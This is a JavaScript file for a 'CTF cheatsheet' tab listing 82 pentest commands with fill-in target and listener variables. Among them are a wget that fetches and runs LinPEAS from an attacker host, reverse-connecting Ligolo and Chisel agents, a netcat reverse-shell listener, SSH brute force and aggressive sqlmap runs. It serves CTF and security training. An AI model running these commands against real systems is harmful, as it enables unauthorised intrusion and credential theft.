/* BLACK STROKE v5 — CTF CHEATSHEET TAB (82 commands, offline file:// safe) */
(function () {
  "use strict";

  var STORE_KEY = "bs_v5_cs_vars";
  var VAR_DEFS = [
    { key: "TARGET",   label: "{TARGET}",   ph: "10.10.10.10" },
    { key: "DOMAIN",   label: "{DOMAIN}",   ph: "example.thm" },
    { key: "LHOST",    label: "{LHOST}",    ph: "10.10.14.5" },
    { key: "LPORT",    label: "{LPORT}",    ph: "4444" },
    { key: "FILE",     label: "{FILE}",     ph: "challenge.bin" },
    { key: "WORDLIST", label: "{WORDLIST}", ph: "/usr/share/wordlists/rockyou.txt" },
    { key: "USER",     label: "{USER}",     ph: "admin" },
    { key: "PASS",     label: "{PASS}",     ph: "password123" }
  ];
  var VAR_RX = /(\{(?:TARGET|DOMAIN|LHOST|LPORT|FILE|WORDLIST|USER|PASS)\})/g;

  var CMDS = [
    /* RECON & ENUMERATION (10) */
    { cat:"RECON", title:"Nmap Default Scripts + Version", note:"Save normal, XML, and grepable output (-oA).", cmd:"nmap -sC -sV -oA scan_results {TARGET}" },
    { cat:"RECON", title:"Nmap Full TCP Port Scan", note:"Fast scan across all 65,535 TCP ports.", cmd:"nmap -p- -T4 --min-rate=1000 {TARGET}" },
    { cat:"RECON", title:"Nmap Top 200 UDP Ports", note:"Checks common UDP services (DNS, SNMP, NTP, TFTP).", cmd:"nmap -sU --top-ports 200 {TARGET}" },
    { cat:"RECON", title:"Nmap Vulnerability Scripts", note:"Run NSE vuln script category against target.", cmd:"nmap --script vuln {TARGET}" },
    { cat:"RECON", title:"DNS Zone Transfer (AXFR)", note:"Dump full zone if DNS server allows transfers.", cmd:"dig axfr @{TARGET} {DOMAIN}" },
    { cat:"RECON", title:"Passive Subdomain Enumeration", note:"Collect subdomains via subfinder.", cmd:"subfinder -d {DOMAIN} -o subdomains.txt" },
    { cat:"RECON", title:"SMB Anonymous Share List", note:"List SMB shares with null session.", cmd:"smbclient -L //{TARGET} -N" },
    { cat:"RECON", title:"NetExec SMB Null Share Enum", note:"nxc replaces archived CrackMapExec.", cmd:"nxc smb {TARGET} -u '' -p '' --shares" },
    { cat:"RECON", title:"NetExec SMB Auth Share Enum", note:"Check readable/writable shares with creds.", cmd:"nxc smb {TARGET} -u {USER} -p {PASS} --shares" },
    { cat:"RECON", title:"SNMP v2c Walk (public)", note:"Enumerate SNMP tree with public community.", cmd:"snmpwalk -v2c -c public {TARGET}" },

    /* WEB FUZZING & SQLI (8) */
    { cat:"WEB & SQLI", title:"Feroxbuster Recursive Dir Scan", note:"Fast recursive content discovery with extensions.", cmd:"feroxbuster -u http://{TARGET} -w {WORDLIST} -x php,html,js" },
    { cat:"WEB & SQLI", title:"Gobuster Directory Scan", note:"Classic 50-thread directory brute-force.", cmd:"gobuster dir -u http://{TARGET} -w {WORDLIST} -t 50" },
    { cat:"WEB & SQLI", title:"ffuf LFI Fuzzing", note:"Filter 404 responses while testing traversal.", cmd:'ffuf -u "http://{TARGET}/page?file=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt -fc 404' },
    { cat:"WEB & SQLI", title:"ffuf SSRF Fuzzing", note:"Match root: in responses to flag file reads.", cmd:'ffuf -u "http://{TARGET}/fetch?url=FUZZ" -w /usr/share/seclists/Discovery/Web-Content/ssrf.txt -mr "root:"' },
    { cat:"WEB & SQLI", title:"SQLmap Enumerate Databases", note:"Non-interactive SQLi discovery on URL param.", cmd:'sqlmap -u "http://{TARGET}/page?id=1" --dbs --batch' },
    { cat:"WEB & SQLI", title:"SQLmap From Burp Request", note:"Replay saved HTTP request with high level/risk.", cmd:"sqlmap -r request.txt --level 5 --risk 3 --batch" },
    { cat:"WEB & SQLI", title:"curl Through Burp Proxy", note:"Send HTTPS request through 127.0.0.1:8080.", cmd:"curl -x http://127.0.0.1:8080 -k https://{TARGET}" },
    { cat:"WEB & SQLI", title:"curl Response Headers Only", note:"Quick banner, cookie, and CSP inspection.", cmd:"curl -s -I http://{TARGET}" },

    /* PASSWORDS & HASHES (7) */
    { cat:"PASSWORDS", title:"Hashcat Auto-Identify Hash", note:"Suggest matching hash mode numbers.", cmd:"hashcat --identify hashes.txt" },
    { cat:"PASSWORDS", title:"Hashcat NTLM + best64 Rules", note:"Mode 1000 dictionary attack with rule mutations.", cmd:"hashcat -m 1000 -a 0 hashes.txt {WORDLIST} -r /usr/share/hashcat/rules/best64.rule" },
    { cat:"PASSWORDS", title:"Hashcat Common CTF Modes", note:"0=MD5 100=SHA1 1000=NTLM 1400=SHA256 3200=bcrypt 5600=NetNTLMv2 13100=Kerberoast 18200=AS-REP 22000=WPA2", cmd:"hashcat -m 0 -a 0 hashes.txt {WORDLIST}" },
    { cat:"PASSWORDS", title:"Hashcat Mask Brute-Force", note:"Upper + 4 lower + 4 digits pattern.", cmd:"hashcat -m 0 -a 3 hashes.txt ?u?l?l?l?l?d?d?d?d" },
    { cat:"PASSWORDS", title:"Hashcat Show Cracked", note:"Display already-recovered hashes from potfile.", cmd:"hashcat -m 0 hashes.txt --show" },
    { cat:"PASSWORDS", title:"John the Ripper Wordlist", note:"CPU wordlist cracking with auto format detect.", cmd:"john --wordlist={WORDLIST} hashes.txt" },
    { cat:"PASSWORDS", title:"Hydra SSH Brute-Force", note:"4 parallel tasks to avoid SSH throttling.", cmd:"hydra -l {USER} -P {WORDLIST} {TARGET} ssh -t 4" },

    /* FORENSICS & STEGO (11) */
    { cat:"FORENSICS", title:"File Type + EXIF Metadata", note:"Verify true magic bytes and inspect metadata.", cmd:"file {FILE} && exiftool {FILE}" },
    { cat:"FORENSICS", title:"Binwalk v3 Signature Scan", note:"Rust rewrite (binwalk3); lists embedded offsets.", cmd:"binwalk3 {FILE}" },
    { cat:"FORENSICS", title:"Binwalk v3 Extract", note:"Extract carved payloads into ./out (default extractions/).", cmd:"binwalk3 -e -C ./out {FILE}" },
    { cat:"FORENSICS", title:"Binwalk v3 Recursive Extract", note:"Matryoshka extract with no -d depth limit.", cmd:"binwalk3 -Me -C ./out {FILE}" },
    { cat:"FORENSICS", title:"Binwalk v3 Entropy Analysis", note:"Plot entropy to spot encrypted/compressed regions.", cmd:"binwalk3 -E {FILE}" },
    { cat:"FORENSICS", title:"Binwalk v3 JSON Log", note:"Save scan results as structured JSON.", cmd:"binwalk3 -l scan.json {FILE}" },
    { cat:"FORENSICS", title:"Binwalk v3 List Signatures", note:"Show all supported embedded file signatures.", cmd:"binwalk3 -L" },
    { cat:"FORENSICS", title:"Foremost File Carving", note:"Recover deleted/embedded files by header/footer.", cmd:"foremost -i {FILE} -o ./carved" },
    { cat:"FORENSICS", title:"zsteg PNG/BMP LSB Scan", note:"Checks bit-planes, channels, and chunk anomalies.", cmd:"zsteg {FILE}" },
    { cat:"FORENSICS", title:"Steghide Extract", note:"Extract hidden data from JPEG/WAV/BMP.", cmd:"steghide extract -sf {FILE}" },
    { cat:"FORENSICS", title:"Filter GPS Metadata", note:"Check EXIF tags for embedded coordinates.", cmd:"exiftool {FILE} | grep -i gps" },

    /* VOLATILITY 3 MEMORY (14) */
    { cat:"VOLATILITY 3", title:"Windows OS Info", note:"Auto-detects symbols; no --profile flag needed.", cmd:"vol -f {FILE} windows.info" },
    { cat:"VOLATILITY 3", title:"Process List (pslist)", note:"Walk active EPROCESS doubly-linked list.", cmd:"vol -f {FILE} windows.pslist" },
    { cat:"VOLATILITY 3", title:"Process Pool Scan (psscan)", note:"Spots hidden or recently terminated processes.", cmd:"vol -f {FILE} windows.psscan" },
    { cat:"VOLATILITY 3", title:"Process Tree (pstree)", note:"Parent-child hierarchy view.", cmd:"vol -f {FILE} windows.pstree" },
    { cat:"VOLATILITY 3", title:"Process Command Lines", note:"Inspect launch args for scripts or flags.", cmd:"vol -f {FILE} windows.cmdline" },
    { cat:"VOLATILITY 3", title:"Network Connections (netscan)", note:"List active and closed sockets.", cmd:"vol -f {FILE} windows.netscan" },
    { cat:"VOLATILITY 3", title:"Malfind RWX Dump", note:"Global -o flag sits before the plugin name.", cmd:"vol -f {FILE} -o ./dump windows.malfind --dump --pid <PID>" },
    { cat:"VOLATILITY 3", title:"Search Memory File Objects", note:"Grep file handles for flag or user documents.", cmd:'vol -f {FILE} windows.filescan | grep -i "flag"' },
    { cat:"VOLATILITY 3", title:"Dump Process Executable", note:"Extract binary image for target PID.", cmd:"vol -f {FILE} -o ./dump windows.pslist --pid <PID> --dump" },
    { cat:"VOLATILITY 3", title:"Dump Process Mapped Memory", note:"Extract full virtual memory map for PID.", cmd:"vol -f {FILE} -o ./dump windows.memmap --dump --pid <PID>" },
    { cat:"VOLATILITY 3", title:"List Registry Hives", note:"Locate SYSTEM, SAM, SOFTWARE, and NTUSER hives.", cmd:"vol -f {FILE} windows.registry.hivelist" },
    { cat:"VOLATILITY 3", title:"Print Registry Key", note:"Read Run/version keys from memory hives.", cmd:'vol -f {FILE} windows.registry.printkey --key "Software\\Microsoft\\Windows\\CurrentVersion"' },
    { cat:"VOLATILITY 3", title:"UserAssist Execution History", note:"Shows GUI programs executed by the user.", cmd:"vol -f {FILE} windows.registry.userassist" },
    { cat:"VOLATILITY 3", title:"VAD YARA Scan", note:"Scan process memory regions with YARA rules.", cmd:"vol -f {FILE} windows.vadyarascan --yara-file rules.yar" },

    /* NETWORK & PCAP (5) */
    { cat:"PCAP & TSHARK", title:"Extract HTTP Requests", note:"Print source IP, Host header, and URI.", cmd:'tshark -r {FILE} -Y "http.request" -T fields -e ip.src -e http.host -e http.request.uri' },
    { cat:"PCAP & TSHARK", title:"Extract DNS Queries", note:"Useful for spotting DNS tunneling / exfil.", cmd:'tshark -r {FILE} -Y "dns.flags.response == 0" -T fields -e dns.qry.name' },
    { cat:"PCAP & TSHARK", title:"Follow TCP Stream 0", note:"Dump stream conversation as ASCII text.", cmd:"tshark -r {FILE} -q -z follow,tcp,ascii,0" },
    { cat:"PCAP & TSHARK", title:"Export HTTP Objects", note:"Carve transferred files out of HTTP traffic.", cmd:'tshark -r {FILE} --export-objects "http,./http_objs"' },
    { cat:"PCAP & TSHARK", title:"Grep Printable PCAP Strings", note:"Fast flag/credential sweep on raw capture.", cmd:'strings {FILE} | grep -iE "flag|ctf|pass|key"' },

    /* PRIVILEGE ESCALATION (9) */
    { cat:"PRIVESC", title:"Linux Sudo Rights", note:"Check NOPASSWD / GTFOBins entries first.", cmd:"sudo -l" },
    { cat:"PRIVESC", title:"Linux SUID Binaries", note:"Find root-owned executables with SUID bit.", cmd:"find / -perm -u=s -type f 2>/dev/null" },
    { cat:"PRIVESC", title:"Linux System Crontab", note:"Check scheduled tasks and writable scripts.", cmd:"cat /etc/crontab" },
    { cat:"PRIVESC", title:"Fetch & Run LinPEAS", note:"Pull linpeas.sh from your staging HTTP server.", cmd:"wget http://{LHOST}:{LPORT}/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh" },
    { cat:"PRIVESC", title:"Check Container Cgroup", note:"Spot Docker/LXC containerization via cgroups.", cmd:"cat /proc/1/cgroup | grep -i docker" },
    { cat:"PRIVESC", title:"Check .dockerenv Marker", note:"Quick check for container root directory.", cmd:'find / -name ".dockerenv" 2>/dev/null' },
    { cat:"PRIVESC", title:"Windows Token Privileges", note:"Look for SeImpersonate or SeBackup privileges.", cmd:"whoami /priv" },
    { cat:"PRIVESC", title:"Windows Unquoted Service Paths", note:"Find auto-start services outside C:\\Windows.", cmd:'wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\\windows"' },
    { cat:"PRIVESC", title:"WinPEAS Quick Scan", note:"Run fast triage checks without heavy noise.", cmd:".\\winPEASany.exe quiet fast searchfast" },

    /* PIVOTING & TUNNELING (8) */
    { cat:"PIVOTING", title:"Ligolo-ng Proxy Listener", note:"Run on Kali host before starting agent.", cmd:"./proxy -selfcert -laddr 0.0.0.0:11601" },
    { cat:"PIVOTING", title:"Ligolo-ng Target Agent", note:"Connect back from pivot machine to Kali.", cmd:"./agent -connect {LHOST}:11601 -ignore-cert" },
    { cat:"PIVOTING", title:"Ligolo-ng Host Route", note:"Add route to pivot host via ligolo tun device.", cmd:"ip route add 240.0.0.1/32 dev ligolo" },
    { cat:"PIVOTING", title:"Ligolo-ng Reverse Forward", note:"Inside proxy session: catch callbacks on Kali.", cmd:"listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:{LPORT} --tcp" },
    { cat:"PIVOTING", title:"Chisel Reverse Server", note:"Start reverse SOCKS5 server on Kali.", cmd:"chisel server -p 8000 --reverse" },
    { cat:"PIVOTING", title:"Chisel Reverse SOCKS Client", note:"Connect target back to expose SOCKS5 proxy.", cmd:"chisel client {LHOST}:8000 R:socks" },
    { cat:"PIVOTING", title:"SSH Local Port Forward", note:"Expose internal target:80 on localhost:8080.", cmd:"ssh -L 8080:127.0.0.1:80 {USER}@{TARGET}" },
    { cat:"PIVOTING", title:"SSH Dynamic SOCKS5 Proxy", note:"Route proxychains tools via localhost:1080.", cmd:"ssh -D 1080 -N {USER}@{TARGET}" },

    /* RE, PWN & SHELLS (6) */
    { cat:"RE / PWN", title:"Binary Triage & Checksec", note:"Check arch, PIE, NX, Canary, and RELRO.", cmd:"file {FILE} && checksec --file={FILE}" },
    { cat:"RE / PWN", title:"ELF Header Inspection", note:"View entry point, class, and machine type.", cmd:"readelf -h {FILE}" },
    { cat:"RE / PWN", title:"Disassemble Intel Syntax", note:"Quick peek at first 60 assembly instructions.", cmd:"objdump -d -M intel {FILE} | head -n 60" },
    { cat:"RE / PWN", title:"Netcat Listener (rlwrap)", note:"Reverse shell catch with arrow-key history.", cmd:"rlwrap nc -lvnp {LPORT}" },
    { cat:"RE / PWN", title:"Upgrade Shell to Full PTY", note:"Run inside dumb reverse shell.", cmd:"python3 -c 'import pty; pty.spawn(\"/bin/bash\")'" },
    { cat:"RE / PWN", title:"Python Staging HTTP Server", note:"Serve payloads or linpeas from current folder.", cmd:"python3 -m http.server {LPORT}" },

    /* OSINT & MISC (4) */
    { cat:"OSINT & MISC", title:"WHOIS Domain Lookup", note:"Check registrar, creation date, and contacts.", cmd:"whois {DOMAIN}" },
    { cat:"OSINT & MISC", title:"Sherlock Username Search", note:"Enumerate matching social profiles for handle.", cmd:"sherlock {USER}" },
    { cat:"OSINT & MISC", title:"Google Dork: Exposed PDFs", note:"Paste into search engine for target docs.", cmd:"site:{DOMAIN} filetype:pdf" },
    { cat:"OSINT & MISC", title:"Google Cache Pattern", note:"Inspect cached copy of a target page.", cmd:"cache:http://{DOMAIN}" }
  ];

  function escHtml(s) {
    return String(s || "").replace(/[&<>"']/g, function (c) {
      return ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c];
    });
  }

  function loadVars() {
    var obj = {};
    VAR_DEFS.forEach(function (v) { obj[v.key] = ""; });
    try {
      var saved = JSON.parse(localStorage.getItem(STORE_KEY) || "{}");
      if (saved && typeof saved === "object") {
        VAR_DEFS.forEach(function (v) {
          if (typeof saved[v.key] === "string") obj[v.key] = saved[v.key];
        });
      }
    } catch (e) {}
    return obj;
  }

  function saveVars(vars) {
    try { localStorage.setItem(STORE_KEY, JSON.stringify(vars)); } catch (e) {}
  }

  function fallbackCopy(text, onDone) {
    var ta = document.createElement("textarea");
    ta.value = text;
    ta.setAttribute("readonly", "");
    ta.style.position = "fixed";
    ta.style.top = "-9999px";
    ta.style.left = "-9999px";
    document.body.appendChild(ta);
    ta.select();
    try { document.execCommand("copy"); } catch (e) {}
    document.body.removeChild(ta);
    onDone();
  }

  function copyText(text, onDone) {
    if (navigator.clipboard && navigator.clipboard.writeText && window.isSecureContext) {
      navigator.clipboard.writeText(text).then(onDone, function () { fallbackCopy(text, onDone); });
    } else {
      fallbackCopy(text, onDone);
    }
  }

  function init() {
    window.BS_CS_CMDS = CMDS;
    var wrap    = document.querySelector(".bs-tools-wrap");
    var modeBar = document.getElementById("bs-mode-bar");
    if (!wrap || !modeBar) {
      console.warn("[bs-v5-cheatsheet] #bs-mode-bar not found; make sure bs-v5-arsenal.js loads first.");
      return;
    }
    if (document.getElementById("bs-mode-cheatsheet")) return;

    var vars = loadVars();
    var curCat = "ALL";

    function substitute(raw) {
      return raw.replace(VAR_RX, function (tok) {
        var key = tok.slice(1, -1);
        return vars[key] ? vars[key] : tok;
      });
    }

    function highlightCmd(raw) {
      var parts = raw.split(VAR_RX);
      var out = "";
      for (var i = 0; i < parts.length; i++) {
        var p = parts[i];
        if (i % 2 === 1) {
          var key = p.slice(1, -1);
          if (vars[key]) {
            out += '<span class="bs-cs-var is-set">' + escHtml(vars[key]) + '</span>';
          } else {
            out += '<span class="bs-cs-var">' + escHtml(p) + '</span>';
          }
        } else {
          out += escHtml(p);
        }
      }
      return out;
    }

    // 1. Add top mode button
    var tabBtn = document.createElement("button");
    tabBtn.type = "button";
    tabBtn.className = "bs-mode-btn";
    tabBtn.setAttribute("data-mode", "cheatsheet");
    tabBtn.textContent = "CTF CHEATSHEET (" + CMDS.length + " CMDS)";
    modeBar.appendChild(tabBtn);

    // 2. Build CheatSheet pane
    var cats = ["ALL"];
    CMDS.forEach(function (c) { if (cats.indexOf(c.cat) < 0) cats.push(c.cat); });

    var pane = document.createElement("div");
    pane.id = "bs-mode-cheatsheet";
    pane.className = "bs-mode-pane is-hidden";

    pane.innerHTML =
      '<div class="bs-cs-vars-card">' +
        '<div class="bs-cs-vars-hdr">' +
          '<span class="bs-t-label">LIVE VARIABLES (AUTO-SUBSTITUTES IN ALL COMMANDS &amp; COPY)</span>' +
          '<button type="button" class="bs-t-btn" id="bs-cs-reset">RESET VARS</button>' +
        '</div>' +
        '<div class="bs-cs-vars-grid">' +
          VAR_DEFS.map(function (v) {
            var val = vars[v.key] || "";
            return '<div class="bs-cs-field">' +
                     '<label for="bs-cs-v-' + v.key + '">' + v.label + '</label>' +
                     '<input type="text" id="bs-cs-v-' + v.key + '" class="bs-cs-vinput' + (val ? ' has-val' : '') + '" data-cs-var="' + v.key + '" value="' + escHtml(val) + '" placeholder="' + escHtml(v.ph) + '" />' +
                   '</div>';
          }).join("") +
        '</div>' +
      '</div>' +
      '<div class="bs-cs-filter">' +
        '<div class="bs-ar-cats" id="bs-cs-cats">' +
          cats.map(function (c, i) {
            return '<button type="button" class="bs-ar-cat' + (i === 0 ? ' is-active' : '') + '" data-cs-cat="' + escHtml(c) + '">' + escHtml(c) + '</button>';
          }).join("") +
        '</div>' +
        '<div class="bs-cs-search-row">' +
          '<input type="text" id="bs-cs-search" class="bs-ar-search" placeholder="Search ' + CMDS.length + ' commands (nmap, ffuf, binwalk3, vol, tshark, ligolo, chisel, hashcat...)" />' +
          '<button type="button" class="bs-t-btn" id="bs-cs-clr-search">CLEAR</button>' +
          '<span class="bs-cs-meta" id="bs-cs-count">' + CMDS.length + ' / ' + CMDS.length + ' cmds</span>' +
        '</div>' +
      '</div>' +
      '<div class="bs-cs-list" id="bs-cs-list"></div>';

    wrap.appendChild(pane);

    var listEl  = document.getElementById("bs-cs-list");
    var srchEl  = document.getElementById("bs-cs-search");
    var cntEl   = document.getElementById("bs-cs-count");
    var catsEl  = document.getElementById("bs-cs-cats");

    function renderCards() {
      var q = srchEl.value.trim().toLowerCase();
      var matches = [];
      for (var i = 0; i < CMDS.length; i++) {
        var c = CMDS[i];
        if (curCat !== "ALL" && c.cat !== curCat) continue;
        if (q && (c.cat + " " + c.title + " " + c.note + " " + c.cmd).toLowerCase().indexOf(q) < 0) continue;
        matches.push({ idx: i, item: c });
      }
      cntEl.textContent = matches.length + " / " + CMDS.length + " cmds";
      if (!matches.length) {
        listEl.innerHTML = '<div class="bs-cs-empty">No commands match that filter.</div>';
        return;
      }
      listEl.innerHTML = matches.map(function (m) {
        var it = m.item;
        return '<div class="bs-cs-card">' +
                 '<div class="bs-cs-card-top">' +
                   '<div>' +
                     '<h3 class="bs-cs-card-title">' + escHtml(it.title) + '</h3>' +
                     '<span class="bs-cs-card-cat">' + escHtml(it.cat) + '</span>' +
                   '</div>' +
                   '<button type="button" class="bs-cs-copy" data-cs-copy="' + m.idx + '">COPY</button>' +
                 '</div>' +
                 '<code class="bs-cs-code" data-cs-code="' + m.idx + '">' + highlightCmd(it.cmd) + '</code>' +
                 '<p class="bs-cs-note">' + escHtml(it.note) + '</p>' +
               '</div>';
      }).join("");
    }

    function refreshVarDisplay() {
      listEl.querySelectorAll("[data-cs-code]").forEach(function (el) {
        var idx = parseInt(el.getAttribute("data-cs-code"), 10);
        if (CMDS[idx]) el.innerHTML = highlightCmd(CMDS[idx].cmd);
      });
    }

    // 3. Hook mode switching cleanly (no edits to bs-v5-arsenal.js needed)
    modeBar.addEventListener("click", function (e) {
      var b = e.target.closest("[data-mode]");
      if (!b) return;
      pane.classList.toggle("is-hidden", b.getAttribute("data-mode") !== "cheatsheet");
    });

    document.addEventListener("click", function (e) {
      if (e.target.closest("#bs-ar-toauto")) pane.classList.add("is-hidden");
    });

    // 4. Variable bar listeners
    pane.querySelectorAll("[data-cs-var]").forEach(function (inp) {
      inp.addEventListener("input", function () {
        var k = inp.getAttribute("data-cs-var");
        vars[k] = inp.value.trim();
        inp.classList.toggle("has-val", !!vars[k]);
        saveVars(vars);
        refreshVarDisplay();
      });
    });

    document.getElementById("bs-cs-reset").addEventListener("click", function () {
      VAR_DEFS.forEach(function (v) { vars[v.key] = ""; });
      saveVars(vars);
      pane.querySelectorAll("[data-cs-var]").forEach(function (inp) {
        inp.value = "";
        inp.classList.remove("has-val");
      });
      refreshVarDisplay();
    });

    // 5. Category & search listeners
    catsEl.addEventListener("click", function (e) {
      var b = e.target.closest("[data-cs-cat]");
      if (!b) return;
      curCat = b.getAttribute("data-cs-cat");
      catsEl.querySelectorAll("[data-cs-cat]").forEach(function (c) {
        c.classList.toggle("is-active", c === b);
      });
      renderCards();
    });

    srchEl.addEventListener("input", renderCards);
    document.getElementById("bs-cs-clr-search").addEventListener("click", function () {
      srchEl.value = "";
      renderCards();
      srchEl.focus();
    });

    // 6. Per-card COPY button
    listEl.addEventListener("click", function (e) {
      var btn = e.target.closest("[data-cs-copy]");
      if (!btn) return;
      var idx = parseInt(btn.getAttribute("data-cs-copy"), 10);
      var item = CMDS[idx];
      if (!item) return;
      copyText(substitute(item.cmd), function () {
        btn.classList.add("is-copied");
        btn.textContent = "COPIED!";
        clearTimeout(btn._bsT);
        btn._bsT = setTimeout(function () {
          btn.classList.remove("is-copied");
          btn.textContent = "COPY";
        }, 1200);
      });
    });

    renderCards();
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();